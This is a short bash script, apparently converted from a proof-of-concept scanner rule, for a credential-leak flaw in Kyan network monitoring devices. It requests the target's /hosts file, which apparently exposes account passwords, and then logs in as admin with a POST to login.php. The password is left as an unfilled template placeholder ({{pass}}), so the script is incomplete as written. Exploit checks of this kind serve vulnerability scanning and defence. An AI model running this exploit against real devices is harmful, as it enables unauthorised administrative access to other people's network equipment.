#!/bin/bash
# Converted from pocs\kyan-network-monitoring-account-password-leakage.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/hosts"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe POST "$1/login.php" "user=admin&passwd={{pass}}"
